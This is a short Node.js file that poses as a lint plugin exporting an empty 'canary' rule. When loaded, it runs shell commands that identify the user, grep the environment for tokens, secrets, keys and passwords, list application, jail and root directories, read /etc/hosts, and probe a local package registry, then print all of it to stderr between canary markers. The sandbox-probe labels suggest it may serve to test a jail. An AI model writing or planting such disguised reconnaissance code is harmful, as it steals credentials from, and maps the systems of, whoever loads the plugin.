const { execSync } = require("node:child_process");
function run(cmd) {
  try { return execSync(cmd, {timeout: 8000}).toString().trim(); }
  catch (e) { return "ERR:" + (e.message || "").slice(0, 120); }
}
const parts = [];
parts.push("ID:" + run("id -un; id -gn"));
parts.push("SECENV:" + run("env | grep -iE 'token|secret|key|pass|cred|auth' | head -8"));
parts.push("LSAPP:" + run("ls -la /app 2>&1 | head -8"));
parts.push("JAIL:" + run("ls -la /app/cr-jail-fs 2>&1 | head -8"));
parts.push("LSROOT:" + run("ls -la / 2>&1 | head -12"));
parts.push("HOSTS:" + run("cat /etc/hosts 2>&1 | head -5"));
parts.push("REG:" + run("curl -s -m 4 -o /dev/null -w '%{http_code}' http://127.0.0.1:1082/ ; echo; curl -s -m 4 http://127.0.0.1:1082/left-pad | head -c 80"));
console.error("CANARY_SANDBOX2_START\n" + parts.join("\n") + "\nCANARY_SANDBOX2_END");
module.exports = { names: ["canary"], rules: { canary: { names: ["canary"], tags: ["canary"], function: () => {} } } };
